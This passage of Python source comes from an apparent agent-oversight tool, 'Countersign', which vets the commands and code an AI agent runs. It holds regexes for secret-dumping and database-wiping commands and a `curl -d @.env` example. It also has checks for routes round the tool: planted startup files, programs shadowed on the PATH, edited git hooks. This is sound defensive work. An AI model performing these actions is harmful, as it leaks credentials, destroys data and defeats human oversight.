        p = p if p.is_absolute() else _cwd(policy) / p
        data = p.read_bytes()[:_SCRIPT_LIMIT]
        encoding, _ = tokenize.detect_encoding(io.BytesIO(data).readline)
        return data.decode(encoding, errors="replace")
    except Exception:
        return None


def _local_module_check(folder: Path, policy: dict):
    """For the code's imports: a module file beside it (which Python takes first, even over its own `os`)."""
    def check(name: str):
        try:
            hits = [folder / f"{name}.py", folder / f"{name}.pyc", folder / name]
            hits += [x for x in folder.glob(f"{name}.*") if x.suffix in (".so", ".pyd", ".pth")]
            found = next((h for h in hits if h.exists()), None)
            if found is None:
                return None
            if _outside_project(str(found), policy):
                return "outside"
            cg = _gitmod()
            if cg.run(found.parent, ["ls-files", "--error-unmatch", "--", found.name], timeout=5)[0] != 0:
                return "untracked"
            if found.is_file() and cg.run(found.parent, ["diff", "--quiet", "HEAD", "--", found.name], timeout=5)[0] != 0:
                return "changed"
            return "tracked"
        except Exception:
            return "untracked"
    return check


_VET_WHAT = {"read": "the file it reads", "write": "the file it writes", "delete": "what it deletes", "move": "what it moves",
             "copy": "what it copies", "change": "the file it changes", "run": "the command it runs",
             "net": "where it sends data", "sql": "the SQL it runs"}


def _vet_paths(value, policy: dict, cap: int = 60) -> list:
    """The file names an effect's value stands for: a name, each of several, or what a listing finds right now."""
    cc = _codemod()
    out = []
    for v in cc.alternatives(value):
        if isinstance(v, str):
            out.append(v)
        elif isinstance(v, cc.PathSet):
            out.extend(v.expand(str(_cwd(policy)) if policy.get("_cwd") else os.getcwd(), cap))
    return out[:cap]


_CODE_PROXY = re.compile(r"(?i)(?:https?|all|ftp|socks5?h?)_proxy|\bproxies\s*=|ProxyHandler|set_proxy|\bproxy\s*[=:]|ProxyAgent|"
                         r"\bdispatcher\s*:")


def _vet_code(a, code: str, policy: dict, depth: int, where: str, operands=(), mode: str = "strict", added=None,
              script: str = "") -> None:
    """Weighs Python code the agent wrote by what each of its effects really is (see bin/countersign_code.py)."""
    cc = _codemod()
    folder = Path(os.path.dirname(os.path.abspath(os.path.join(str(_cwd(policy)), script)))) if script and policy.get("_cwd") \
        else (_cwd(policy) if policy.get("_cwd") else Path.cwd())
    v = cc.Vetter(code, operands, str(_cwd(policy)) if policy.get("_cwd") else os.getcwd(), script)
    v.local_module = _local_module_check(folder, policy)
    try:
        v.run()
    except Exception as err:
        log_error("vet", err)
        v.too_complex = True
    if not v.parsed:
        if mode == "strict":
            _unreadable(a, f"{where} {v.error or 'cannot be parsed'}, so nobody can check what it does before it runs",
                        "None known. Fix the code, or run it as a file you have read.")
        return
    effects = [e for e in v.effects if added is None or e.get("line") in added]
    unknown = [e for e in cc.unresolved(v) if added is None or e.get("line") in added]
    if v.too_complex and mode == "strict":
        _unreadable(a, f"{where} is too long or tangled for Countersign to work through, so nobody has checked all of what it does",
                    "None known. Split it into smaller steps, or read it and approve it.")
    if unknown:
        e = unknown[0]
        spot = f" (line {e['line']}: `{e['text'][:70]}`)" if e.get("text") else ""
        if e.get("why"):
            why = f"{where} {e['why']}{spot}"
        else:
            why = f"{where}: {_VET_WHAT.get(e['kind'], 'what it does')} is only worked out while it runs{spot}, so nobody can check it first"
        if len(unknown) > 1:
            why += f" ({len(unknown) - 1} more step{'s' if len(unknown) > 2 else ''} like this)"
        _unreadable(a, why, "None known. Ask for the plain version (the paths, commands and addresses written out), "
                            "or read the code and approve it.")
    # A project module it imports that has changed since the last commit: its changed lines are checked too
    for name, trust in v.mod_trust.items():
        if trust == "changed" and depth < 3:
            mod_path = str(folder / f"{name}.py")
            mod_mode, mod_added = _provenance(mod_path, policy)
            source = _script_source(mod_path, policy)
            if source is not None and mod_mode == "changed":
                _vet_code(a, source, policy, depth + 1, f"`{name}.py` (imported, changed since the last commit)",
                          mode="changed", added=mod_added, script=mod_path)
    known = [e for e in effects if e not in unknown]
    sends = any(e["kind"] == "net" and e.get("sends") for e in known)
    # A proxy the code sets (HTTP_PROXY, proxies=…, a proxy agent) receives even its calls to this computer
    proxied = bool(_CODE_PROXY.search(code))
    secrets = []
    for e in known:
        kind, value = e["kind"], e["value"]
        if kind == "read" and not e.get("db"):
            for p in _vet_paths(value, policy):
                if is_secret_path(p, policy) or _SECRETISH.search(p.replace("\\", "/")):
                    secrets.append(p)
        elif kind in ("write", "change"):
            paths = _vet_paths(value, policy)
            lost = _lost_files(paths, policy) if kind == "write" else []
            secret = [p for p in paths if is_secret_path(p, policy)]
            if lost:
                a.add("destructive", f"{where} writes over or moves away `{lost[0][0]}`, {_LOSS_WHY[lost[0][1]]}",
                      "None: if it was replaced or moved away, git can't bring it back.")
            elif secret:
                a.add("secrets", f"{where} changes `{secret[0]}`, which holds passwords or keys", "Put the old values back.")
            for p in paths:
                _vet_target_checks(a, p, where, policy)
        elif kind in ("delete", "move", "copy"):
            if kind == "delete":
                paths = _vet_paths(value, policy)
                line = ("rm -rf -- " if e.get("tree") else "rm -f -- ") + _join(paths) if paths else ""
            else:
                src, dst = value
                srcs, dsts = _vet_paths(src, policy), _vet_paths(dst, policy)
                paths = srcs + dsts
                line = ("mv -- " if kind == "move" else "cp -r -- ") + _join(srcs + dsts[:1]) if srcs and dsts else ""
            if line and depth < 3:
                inner = analyse_command(line, policy, depth + 1)
                for f in inner.findings:
                    if f["cat"] not in ("read", "run"):
                        a.add(f["cat"], f"{where} {f['why']}", f.get("undo"))
            for p in paths:
                _vet_target_checks(a, p, where, policy)
        elif kind == "run" and depth < 3:
            cmds = [x if isinstance(x, str) else _join(list(x)) for x in cc.alternatives(value) if isinstance(x, (str, tuple))]
            sub = dict(policy, _cwd=os.path.join(str(_cwd(policy)), e["cwd"])) if e.get("cwd") and policy.get("_cwd") else policy
            for c in cmds[:5]:
                inner = analyse_command(c, sub, depth + 1)
                for f in inner.findings:
                    if f["cat"] not in ("read", "run"):
                        a.add(f["cat"], f"{where} runs `{c[:60]}`: {f['why']}", f.get("undo"),
                              **{k: x for k, x in f.items() if k not in ("cat", "why", "undo")})
        elif kind == "sql":
            for stmt in (_split_sql(value) if isinstance(value, str) else [])[:20]:
                k, why = _sql_kind(stmt)
                if k == "destructive":
                    a.add("destructive", f"{where} runs SQL that {why}", _BACKUP_UNDO)
                    break
        elif kind == "net":
            hosts = [_host(u) if "://" in u else u for u in cc.alternatives(value) if isinstance(u, str)]
            uploads = [u for x in e.get("uploads", ()) for u in _vet_paths(x, policy)]
            host = hosts[0] if hosts else ""
            local = bool(hosts) and all(_is_local(h) for h in hosts) and not proxied
            if uploads:
                a.add("exfiltration", f"{where} sends {_describe(uploads)} to {host or 'another computer'}"
                      + (" (a server on this computer can pass it on anywhere)" if local else ""),
                      "Can't be recalled once sent. If it held passwords or keys, change them.")
            elif e.get("sends") and hosts and not local:
                a.add("publish", f"{where} sends data to {host}" + (" through a proxy it sets" if proxied else ""),
                      "Undo through that service, if it allows it.")
    if secrets:
        secrets = sorted(set(secrets))
        if sends:
            a.add("exfiltration", f"{where} reads {_describe(secrets)} and sends data over the network",
                  "Can't be recalled once sent. If it held passwords or keys, change them.")
        else:
            a.add("secrets", f"{where} reads {_describe(secrets)}, which holds passwords or keys; its contents would reach the AI",
                  "Nothing to undo once read. Keep secrets out of the AI's view.")


def _vet_target_checks(a, path: str, where: str, policy: dict) -> None:
    """A file code writes, moves or deletes that matters beyond its contents: Countersign's own files, the
    project's git hooks, a program on the PATH, a file Python runs at every start."""
    if _touches_countersign(path):
        a.add("policy", f"{where} changes Countersign's own rules or records, or settings that can switch it off")
    if re.search(r"\.git[/\\]hooks(?:[/\\]|$)", path):
        a.add("bypass", f"{where} changes the project's git hooks (`.git/hooks`), which run its own checks before commits and pushes",
              "Put the hook back from another clone, or reinstall it (`countersign.py git-hook install`).")
    if _plants_startup_code(path):
        a.add("policy", f"{where} writes `{os.path.basename(path)}`, which Python runs every time it starts",
              "Delete the file it wrote.")
    if _shadowed_program("tee " + _join([path]), "tee", policy):
        a.add("policy", f"{where} puts a program named `{os.path.basename(path)}` in a folder on the PATH, where it can take the "
              "place of the real one that runs Countersign's checks", "Delete the file it put there.")


def _install_dirs() -> tuple:
    """Folders that hold installed software: the folders on the PATH and the usual install places, never a temp folder
    or the home folder itself."""
    cfg = _knowledge()
    home = Path.home()
    temp = {os.path.realpath(x).lower() for x in (__import__("tempfile").gettempdir(), "/tmp", "/var/tmp", "/dev/shm") if x}
    dirs = []
    for d in (os.environ.get("PATH") or "").split(os.pathsep) + list(cfg.get("install_prefixes", [])):
        d = os.path.expandvars(os.path.expanduser(d.replace("~/", str(home) + "/"))) if d else ""
        if not d or "$" in d or "%" in d:
            continue
        real = os.path.realpath(d)
        low = real.lower()
        if low in temp or any(low.startswith(t + os.sep) for t in temp) or real == str(home) or real in (".", os.sep):
            continue
        dirs.append(real)
    return tuple(dict.fromkeys(dirs))


def _in_install_dir(real: str) -> bool:
    low = real.lower() if os.name == "nt" else real
    for d in _install_dirs():
        dd = d.lower() if os.name == "nt" else d
        if low == dd or low.startswith(dd.rstrip("/\\") + os.sep):
            return True
    return False


def _same_as_installed(real: Path):
    """The name of a known program whose file is byte for byte this one (a copy of git under another name), or None."""
    try:
        size = real.stat().st_size
        if size < 1024 or size > 300_000_000:
            return None
        digest = None
        for name in sorted(_known_programs()):
            found = shutil.which(name)
            if not found or os.path.realpath(found) == str(real):
                continue
            try:
                if os.path.getsize(found) != size:
                    continue
            except OSError:
                continue
            if digest is None:
                digest = hashlib.sha256(real.read_bytes()).hexdigest()
            if hashlib.sha256(Path(found).read_bytes()).hexdigest() == digest:
                return name
    except OSError:
        return None
    return None


def _program_by_path(a, word: str, policy: dict):
    """For a program run by its path (`/tmp/pusher push`, `./build/tool`): None when there is nothing to add, the name
    of the known program it really is (a copy, a link), or False when it is paused here."""
    if not word or ("/" not in word and "\\" not in word) or not policy.get("_cwd"):
        return None
    raw = os.path.expanduser(word.strip("\"'"))
    p = Path(raw) if Path(raw).is_absolute() else _cwd(policy) / raw
    try:
        exists = p.is_file()
    except OSError:
        exists = False
    if not exists:
        src = a.copies.get(word) or next((v for k, v in a.copies.items() if os.path.basename(k) == os.path.basename(word)), None)
        if src:
            found = src if ("/" in src or "\\" in src) else (shutil.which(src) or src)
            if _base(found) in _known_programs():
                a.add("run", f"runs `{word}`, a copy of `{_base(found)}` made by this same command")
                return _base(found)
            _unreadable(a, f"runs `{word}`, a copy of `{src}` that this same command makes first, so nobody can check what it is",
                        "None known. Run the program by its own name.")
            return False
        if any(os.path.basename(m) == os.path.basename(word) for m in a.made_files):
            _unreadable(a, f"runs `{word}`, which this same command makes first, so nobody can check what it is",
                        "None known. Make it in one step, check it, then run it.")
            return False
        return None
    try:
        with p.open("rb") as fh:
            head = fh.read(4096)
    except OSError:
        return None
    if b"\x00" not in head:
        return None                                        # a script: read and weighed as one
    real = Path(os.path.realpath(str(p)))
    twin = _same_as_installed(real)
    if twin:
        a.add("run", f"runs `{word}`, which is a copy of `{twin}`")
        return twin
    if _in_install_dir(str(real)):
        if real.name != p.name and _base(real.name) in _known_programs():
            return _base(real.name)                         # a link to git under another name
        if not _made_this_session(real, policy):
            return None
    outside = _outside_project(str(real), policy)
    if not outside and not _made_this_session(real, policy):
        try:
            cg = _gitmod()
            tracked = cg.run(real.parent, ["ls-files", "--error-unmatch", "--", real.name], timeout=5)[0] == 0
        except Exception:
            tracked = False
        if tracked or policy.get("_session_start") is not None:
            return None
    where = "made during this session" if _made_this_session(real, policy) else (
        "outside this project" if outside else "not in git")
    _unreadable(a, f"runs `{word}`, a program {where} that is neither installed software nor part of this project, "
                   "so Countersign can't tell what it does",
                "None known. Run the installed program by its own name, or build it from the project's code and say so.")
    return False


def _made_this_session(path: Path, policy: dict) -> bool:
    """True when this file was created or changed after the session started (its change time, which a program can't
    set back the way it can set the modification time)."""
    start = policy.get("_session_start")
    if not start:
        return False
    try:
        st = path.stat()
        made = getattr(st, "st_birthtime", None) if os.name == "nt" else None
        return max(st.st_ctime, made or 0) >= start - 1
    except OSError:
        return False


def _plants_startup_code(path: str) -> bool:
    """sitecustomize.py, usercustomize.py and .pth files run whenever Python starts (from site-packages, or the folder
    named by PYTHONPATH): code planted there runs inside every later Python command, Countersign's own included."""
    name = os.path.basename(path.replace("\\", "/")).lower()
    return name in ("sitecustomize.py", "usercustomize.py") or name.endswith(".pth")


@functools.lru_cache(maxsize=1)
def _known_programs() -> frozenset:
    return frozenset(READ_ONLY | SHELLS | INTERPRETERS | DOWNLOADERS | FILE_READERS | DB_CLIENTS | CLOUD | TEST_TOOLS | CHECK_TOOLS
                     | set(_HANDLERS) | {"git", "ssh", "xargs", "find", "eval", "source"})


def _embedded(a, words: list, policy: dict, depth: int) -> None:
    """An unknown program whose arguments hold a known one (`mywrap rm -rf src`, `tool 'curl -d @.env …'`):
    the known part is read too, because the unknown program may well run it."""
    if depth >= 3:
        return
    for i, w in enumerate(words):
        if not w or w.startswith("-"):
            continue
        if " " in w.strip() and _base(w.split()[0]) in _known_programs():
            _absorb(a, analyse_command(w, policy, depth + 1))
            return
        if _base(w) in _known_programs() and _base(w) not in ("true", "false", "test", "[", "help", "yes", "read", "date", "id", "file",
                                                             "type", "history", "free", "column", "nl", "sort", "uniq", "cut", "tr"):
            _absorb(a, analyse_command(_join(words[i:]), policy, depth + 1))
            return


def _package_script(a, manager: str, name: str, policy: dict, depth: int) -> None:
    """Reads the script `npm run <name>` (and its pre/post scripts) or `composer run <name>` would run."""
    manifest = "composer.json" if manager == "composer" else "package.json"
    try:
        data = json.loads((_cwd(policy) / manifest).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return
    scripts = data.get("scripts") if isinstance(data, dict) else None
    if not isinstance(scripts, dict):
        return
    for key in ((f"pre{name}", name, f"post{name}") if manager != "composer" else (name,)):
        body = scripts.get(key)
        if isinstance(body, list):
            body = " && ".join(str(x) for x in body if not str(x).startswith("@"))
        if not isinstance(body, str) or depth >= 3:
            continue
        inner = analyse_command(body, policy, depth + 1)
        for f in inner.findings:
            if f["cat"] not in ("read", "run"):
                a.add(f["cat"], f"the `{key}` script in {manifest} {f['why']}", f.get("undo"),
                      **{k: v for k, v in f.items() if k not in ("cat", "why", "undo")})
        if inner.evidence:
            a.proof(inner.evidence)


def _make_recipe(a, target: str | None, policy: dict, depth: int) -> None:
    """Reads the recipe `make <target>` runs (the first target when none is named)."""
    try:
        text = (_cwd(policy) / "Makefile").read_text(encoding="utf-8", errors="replace")
    except OSError:
        return
    lines = text.splitlines()
    for i, line in enumerate(lines):
        m = re.match(r"^([A-Za-z0-9_./-]+)\s*:(?!=)", line)
        if not m or (target and m.group(1) != target) or m.group(1).startswith("."):
            continue
        recipe = []
        for body in lines[i + 1:]:
            if not body.startswith("\t"):
                break
            recipe.append(body.strip().lstrip("@-+"))
        if recipe and depth < 3:
            inner = analyse_command("\n".join(recipe), policy, depth + 1)
            for f in inner.findings:
                if f["cat"] not in ("read", "run"):
                    a.add(f["cat"], f"`make {m.group(1)}` {f['why']}", f.get("undo"))
        return


# Commands that empty a whole database through a framework
_FRAMEWORK_WIPE = re.compile(r"(?i)\b(migrate:(?:fresh|reset|refresh)|db:wipe|db:(?:drop|reset|purge|schema:load)|"
                             r"manage\.py\s+(?:flush|reset_db|sqlflush)|prisma\s+(?:migrate\s+reset|db\s+push\b[^|;&]*--(?:force-reset|accept-data-loss))|"
                             r"sequelize(?:-cli)?\s+db:(?:drop|migrate:undo:all)|knex\s+migrate:rollback\b[^|;&]*--all|alembic\s+downgrade\s+base|"
                             r"doctrine:(?:schema|database):drop|typeorm\s+schema:drop|ecto\.(?:drop|reset)|supabase\s+db\s+reset|"
                             r"drizzle-kit\s+drop|flask\s+db\s+downgrade\s+base)\b")
# Commands that print stored secrets
_SECRET_COMMANDS = re.compile(r"(?i)^(?:docker\s+(?:container\s+)?inspect|podman\s+inspect|kubectl\s+(?:get|describe)\s+secrets?\b|"
                              r"heroku\s+config(?:\s|$)|vercel\s+env\s+pull|netlify\s+env:(?:list|get)|aws\s+secretsmanager\s+get-secret-value|"
                              r"aws\s+ssm\s+get-parameters?\b.*--with-decryption|gcloud\s+secrets\s+versions\s+access|az\s+keyvault\s+secret\s+show|"
                              r"op\s+(?:read|item\s+get)|doppler\s+secrets|gh\s+auth\s+token|security\s+find-\w+-password\b.*\s-w|"
                              r"git\s+credential\s+fill|vault\s+(?:kv\s+get|read))")
_SECRET_VAR = re.compile(r"\$\{?(?:env:)?([A-Za-z_]*(?:PASSWORD|PASSWD|SECRET|TOKEN|API_?KEY|ACCESS_?KEY|PRIVATE_?KEY|CREDENTIAL|AUTH)[A-Za-z0-9_]*)\}?", re.I)
# Something that opens this computer, or this folder, to the network or the public
_TUNNELS = {"ngrok", "cloudflared", "localtunnel", "lt", "bore", "serveo", "localhost.run", "tunnelmole"}
_LOOPBACK = re.compile(r"(?:^|[\s=:/])(?:127\.0\.0\.1|localhost|::1)(?:[\s:]|$)")


_READ_WHY = {
    "ls": "lists files", "dir": "lists files", "gci": "lists files", "get-childitem": "lists files",
    "cat": "shows a file", "type": "shows a file", "get-content": "shows a file", "gc": "shows a file",
    "head": "shows the start of a file", "tail": "shows the end of a file", "grep": "searches text",
    "rg": "searches text", "findstr": "searches text", "select-string": "searches text", "wc": "counts lines and words",
    "pwd": "shows the current folder", "cd": "changes the current folder", "echo": "prints text",
    "which": "shows where a program is", "where": "shows where a program is", "diff": "compares two files",
    "ps": "lists running programs", "tasklist": "lists running programs", "tree": "shows the folder tree",
    "jq": "reads JSON", "sed": "transforms text (without saving)", "awk": "reads columns of text",
    "test-path": "checks that a path exists", "base64": "encodes or decodes text",
}


# ── per-command rules ─────────────────────────────────────────────────────────────

GIT_BOOKKEEPING = {"add", "commit", "tag", "notes", "push", "send-pack", "http-push", "fetch", "remote", "config", "branch", "log", "status"}
_ATTRIBUTION = re.compile(r"(?im)^\s*co-authored-by:|generated with \[?(claude|copilot|codex|gemini|cursor|chatgpt)|"
                          r"\U0001F916\s*generated|generated by (claude|copilot|codex|gemini|cursor|chatgpt|an ai)")
_HOOKS_OFF_ENV = re.compile(r"(?:^|\s)(HUSKY=0|HUSKY_SKIP_HOOKS=1|LEFTHOOK=0|SKIP_HOOKS=1)(?=\s)")


def _git(a, base, args, flags, text, policy):
    """Git, with record-keeping steps (add, commit, tag, push…) marked so they don't count as changing the code,
    and every step given its reversibility level (GIT_LEVELS), which `.countersign.json` can gate one by one."""
    before = len(a.findings)
    _git_rules(a, base, args, flags, text, policy)
    for finding in a.findings[before:]:
        if finding.get("level") and not finding.get("rule"):
            finding["rule"] = "git.levels." + finding["level"]
    rest = [x for x in args if not x.startswith("-")]
    if rest and rest[0].lower() in GIT_BOOKKEEPING:
        for finding in a.findings[before:]:
            finding["bookkeeping"] = True


_GIT_BUILTINS = {
    "add", "am", "annotate", "apply", "archive", "bisect", "blame", "branch", "bundle", "cat-file", "check-attr", "check-ignore",
    "check-mailmap", "check-ref-format", "checkout", "checkout-index", "cherry", "cherry-pick", "citool", "clean", "clone", "column",
    "commit", "commit-graph", "commit-tree", "config", "count-objects", "credential", "describe", "diff", "diff-files", "diff-index",
    "diff-tree", "difftool", "fetch", "fetch-pack", "filter-branch", "for-each-ref", "for-each-repo", "format-patch", "fsck", "gc",
    "grep", "gui", "hash-object", "help", "hook", "index-pack", "init", "instaweb", "interpret-trailers", "log", "ls-files", "ls-remote",
    "ls-tree", "maintenance", "merge", "merge-base", "merge-file", "merge-tree", "mergetool", "mktag", "mktree", "mv", "name-rev",
    "notes", "pack-objects", "prune", "pull", "push", "range-diff", "read-tree", "rebase", "reflog", "remote", "repack", "replace",
    "request-pull", "rerere", "reset", "restore", "rev-list", "rev-parse", "revert", "rm", "send-email", "shortlog", "show", "show-branch",
    "show-ref", "sparse-checkout", "stash", "status", "stripspace", "submodule", "switch", "symbolic-ref", "tag", "update-index",
    "update-ref", "verify-commit", "verify-tag", "version", "whatchanged", "worktree", "write-tree", "var", "bugreport", "diagnose",
    "range-diff", "unpack-objects", "send-pack", "receive-pack", "upload-pack", "upload-archive", "fast-import", "fast-export",
    "pack-refs", "prune-packed", "mailsplit", "mailinfo", "merge-index", "multi-pack-index", "patch-id", "verify-pack", "show-index",
    "unpack-file", "fmt-merge-msg", "init-db", "replay", "stage", "remote-ext", "remote-fd", "pack-redundant", "fsck-objects",
    "get-tar-commit-id", "update-server-info", "credential-cache", "credential-store", "merge-ours", "merge-recursive",
    "merge-subtree", "submodule--helper", "checkout--worker", "pickaxe"}


def _key_formats() -> list:
    """Keys in a format that gives them away (countersign_knowledge.json, `key_formats`): none of these belong in a
    commit. The browser extension is built from the same list; the ones marked `browser_only` are left to it."""
    out = []
    for f in (_KNOW.get("key_formats") or {}).get("formats") or ():
        if not isinstance(f, dict) or f.get("browser_only"):
            continue
        try:
            out.append((re.compile(f["pattern"], re.IGNORECASE if "i" in str(f.get("flags", "")) else 0), str(f["what"])))
        except (KeyError, TypeError, re.error):
            continue
    return out


_KEY_FORMATS = _key_formats()
_DIFF_LIMIT = 2_000_000


@functools.lru_cache(maxsize=8)
def _project_secret_values(root: str, secret_names: tuple, not_secret: tuple) -> tuple:
    """The values set in the project's own secret files (.env and the like, at the top of the repository): the exact
    strings that must never reach a commit. Read only to compare against what is being committed; kept in memory,
    never written or shown anywhere."""
    values = []
    try:
        entries = sorted(os.listdir(root))[:1000]
    except OSError:
        return ()
    for entry in entries:
        low = entry.lower()
        if not any(fnmatch.fnmatch(low, p.lower()) for p in secret_names) or any(fnmatch.fnmatch(low, p.lower()) for p in not_secret):
            continue
        p = Path(root) / entry
        try:
            if not p.is_file() or p.stat().st_size > 200_000:
                continue
            text = p.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        for line in text.splitlines():
            m = re.match(r"\s*(?:export\s+)?[A-Za-z_][\w.-]*\s*[=:]\s*(.*?)\s*$", line)
            if m:
                value = m.group(1).strip().strip("\"'")
                if len(value) >= 8 and _looks_secret(value):
                    values.append(value)
    return tuple(dict.fromkeys(values))[:200]


def _secrets_in(text: str, values: tuple) -> list:
    """What kinds of key the text holds (never the key itself)."""
    found = [what for pattern, what in _KEY_FORMATS if pattern.search(text)]
    if any(v in text for v in values):
        found.append("a value from the project's secret settings (.env)")
    if not found:
        # The same keys written in base64 or hex (`base64 .env > notes.txt`) are just as readable to anyone who has the commit
        for decoded in _decoded_blobs(text):
            inner = _secrets_in(decoded, values) if len(decoded) < len(text) else []
            if inner:
                return [what + " (encoded)" if "encoded" not in what else what for what in inner]
    return found


_B64_RUN = re.compile(r"[A-Za-z0-9+/_-]{16,}={0,2}")
_HEX_RUN = re.compile(r"\b(?:[0-9a-fA-F]{2}){12,}\b")


def _decoded_blobs(text: str, budget: int = 2_000_000) -> list:
    """Text hidden in base64 or hex runs (lines of base64 wrapped at 64 or 76 characters joined first), decoded."""
    out, used = [], 0
    lines = text.splitlines()
    runs, block = [], []
    for line in lines:
        s = line.strip()
        if s and re.fullmatch(r"[A-Za-z0-9+/_=-]+", s):
            block.append(s)
            continue
        if block:
            runs.append("".join(block))
            block = []
        runs += _B64_RUN.findall(line)
    if block:
        runs.append("".join(block))
    for run in runs:
        if used > budget:
            break
        used += len(run)
        if _HEX_RUN.fullmatch(run):
            try:
                out.append(bytes.fromhex(run).decode("utf-8", "replace"))
            except ValueError:
                pass
            continue
        body = run.rstrip("=")
        for alt in (False, True):
            try:
                raw = base64.b64decode(body + "=" * (-len(body) % 4), altchars=b"-_" if alt else None, validate=True)
            except (ValueError, binascii.Error):
                continue
            decoded = raw.decode("utf-8", "replace")
            if sum(ch.isprintable() or ch in "\r\n\t" for ch in decoded) >= 0.85 * max(len(decoded), 1):
                out.append(decoded)
                break
    for m in _HEX_RUN.finditer(text):
        if used > budget:
            break
        used += len(m.group(0))
        try:
            out.append(bytes.fromhex(m.group(0)).decode("utf-8", "replace"))
        except ValueError:
            pass
    return out


def _added_lines(diff: str) -> str:
    return "\n".join(line[1:] for line in diff[:_DIFF_LIMIT].splitlines() if line.startswith("+") and not line.startswith("+++"))


def _project_hooks(cg, cwd, kinds=("pre-commit", "commit-msg", "prepare-commit-msg", "pre-merge-commit")) -> list:
    """The project's own commit checks that are switched on: hooks in .git/hooks (not the .sample files) or in the
    folder core.hooksPath names."""
    try:
        folder = cg.ok(cwd, "rev-parse", "--git-path", "hooks", timeout=5)
        if not folder:
            return []
        folder = Path(folder) if Path(folder).is_absolute() else Path(cwd) / folder
        return [k for k in kinds if (folder / k).is_file()]
    except Exception:
        return []


def _git_flag(rest: list, letter: str, longs: tuple = ()) -> bool:
    """A git option given alone (-f, --force) or inside combined short options (-rf, -qf, -df)."""
    return any(x in longs or re.fullmatch(rf"-[a-zA-Z]*{letter}[a-zA-Z]*", x) for x in rest)


def _local_git_source(cg, cwd, name: str) -> str:
    """The folder on this computer that `git fetch NAME` reads from (a path, a file:// address, or a remote set to
    one) when it is a working copy or a bundle file, or '' when it is a server or a bare repository."""
    url = name
    if not re.search(r"[/\\]|^\.\.?$|^file:", name):
        url = cg.ok(cwd, "remote", "get-url", name, timeout=5) or ""
    if not url or re.match(r"(?i)^(https?|ssh|git)://|^[\w.-]+@[\w.-]+:", url):
        return ""
    path = url[7:] if url.lower().startswith("file://") else url
    try:
        p = Path(os.path.expanduser(path))
        p = p if p.is_absolute() else Path(cwd) / p
        if p.is_file():                                   # a bundle (git bundle create): commits packed up somewhere else
            return url
        if not p.is_dir():
            return ""
        # A bare repository is a server that happens to be on this disk (commits reach it by push, which is asked
        # about); a working copy is somewhere commits are made, with none of this project's hooks
        return url if cg.ok(str(p), "rev-parse", "--is-bare-repository", timeout=5) == "false" else ""
    except OSError:
        return ""


def _commit_secret_scan(a, cg, cwd: str, sub: str, rest: list, names: list, text: str, policy: dict) -> None:
    """Keys going into a commit: in the changes being committed (added lines only) or in the message. A key in a
    commit stays in the history even after the file is fixed, and leaves with the next push."""
    if not cg or not cwd:
        return
    root = cg.toplevel(cwd)
    values = _project_secret_values(str(root), tuple(policy.get("secret_files") or ()), tuple(policy.get("not_secret_files") or ())) if root else ()
    diff_opts = ["--no-ext-diff", "--no-textconv", "--no-color", "-U0"]
    has_head = cg.ok(cwd, "rev-parse", "-q", "--verify", "HEAD", timeout=5) is not None
    diffs = []

    def diff(*args):
        code, out, _ = cg.run(cwd, ["diff", *diff_opts, *args], timeout=10)
        if code == 0 and out:
            diffs.append(_added_lines(out))

    if sub == "commit":
        diff("--cached")
        # `git add X && git commit`: when this is read nothing is staged yet, so read what the add will stage
        if a.staged and has_head:
            diff("HEAD", "--", *a.staged[:50])
        for name in a.staged[:50]:
            listed = cg.ok(cwd, "ls-files", "-z", "--others", "--exclude-standard", "--", name, timeout=10) or ""
            for rel in [x for x in listed.split("\0") if x][:200]:
                try:
                    p = Path(cwd, rel)
                    if p.is_file() and p.stat().st_size <= _DIFF_LIMIT:
                        diffs.append(p.read_text(encoding="utf-8", errors="replace"))
                except OSError:
                    pass
        every = any(x in ("-a", "--all") for x in rest) or _short_flag(rest, "a")
        # A file the same command copies in and then adds (`cp /tmp/notes.txt notes.txt && git add notes.txt && git
        # commit`) isn't there yet when this is read: what will be committed is the file it is copied from
        for dest, src in list(a.copies.items())[:50]:
            d = os.path.normpath(dest)
            if os.path.exists(os.path.join(cwd, d)) and d not in [os.path.normpath(x) for x in names]:
                continue
            if every or any(n in (".", "-A", "--all", ":/") or os.path.normpath(n) in (d, ".") or d.startswith(os.path.normpath(n) + os.sep)
                            for n in a.staged + names):
                try:
                    p = Path(os.path.expanduser(src))
                    p = p if p.is_absolute() else Path(cwd, p)
                    if p.is_file() and p.stat().st_size <= _DIFF_LIMIT:
                        diffs.append(p.read_text(encoding="utf-8", errors="replace"))
                except OSError:
                    pass
        paths = [n for n in names if os.path.exists(os.path.join(cwd, n))]
        if has_head and every:
            diff("HEAD")
        elif has_head and paths:                          # git commit app.py: the file as it is now
            diff("HEAD", "--", *paths)
    elif sub == "stash" and (not names or names[0] in ("push", "save")) and has_head:
        diff("HEAD")
        if any(x in ("-u", "--include-untracked", "-a", "--all") for x in rest):
            listed = cg.ok(cwd, "ls-files", "-z", "--others", *([] if any(x in ("-a", "--all") for x in rest) else ["--exclude-standard"]),
                           timeout=10) or ""
            for rel in listed.split("\0")[:200]:
                if rel and is_secret_path(rel, policy):
                    diffs.append(f"-----secret file {rel}")
                    a.add("secrets", f"puts `{rel}`, which holds passwords or keys, into a stash commit inside the repository",
                          "`git stash drop` straight after, before anything shares it.", rule="git.sweep_secrets")
                    break
    elif sub == "commit-tree":
        parents, tree, skip = [], None, None
        for x in rest:
            if skip:
                if skip == "-p":
                    parents.append(x)
                skip = None
            elif x in ("-p", "-m", "-F"):
                skip = x
            elif not x.startswith("-") and tree is None:
                tree = x
        if tree:
            if not parents:                               # a first commit: compare with the empty tree
                code, out, _ = cg.run(cwd, ["hash-object", "-t", "tree", "--stdin"], data=b"", timeout=5)
                parents = [out.strip()] if code == 0 and out.strip() else []
            if parents:
                diff(parents[0], tree)
    elif sub == "am":                                     # patches turned into commits
        for n in names[:20]:
            try:
                p = Path(cwd, n)
                if p.is_file():
                    diffs.append(_added_lines(p.read_text(encoding="utf-8", errors="replace")[:_DIFF_LIMIT]))
            except OSError:
                pass
    for i, x in enumerate(rest[:-1]):                     # a message kept in a file: git commit -F msg.txt
        if x in ("-F", "--file") and rest[i + 1] != "-":
            try:
                diffs.append(Path(cwd, rest[i + 1]).read_text(encoding="utf-8", errors="replace")[:200_000])
            except OSError:
                pass
    found = _secrets_in("\n".join(diffs) + "\n" + (a.source or text), values)
    if found:
        a.add("secrets", f"puts {found[0]} into git's history, where it stays even after the file is fixed",
              "Don't commit it. If it was committed: `git reset --soft HEAD~1`, take the key out, and change the key.",
              rule="git.sweep_secrets")


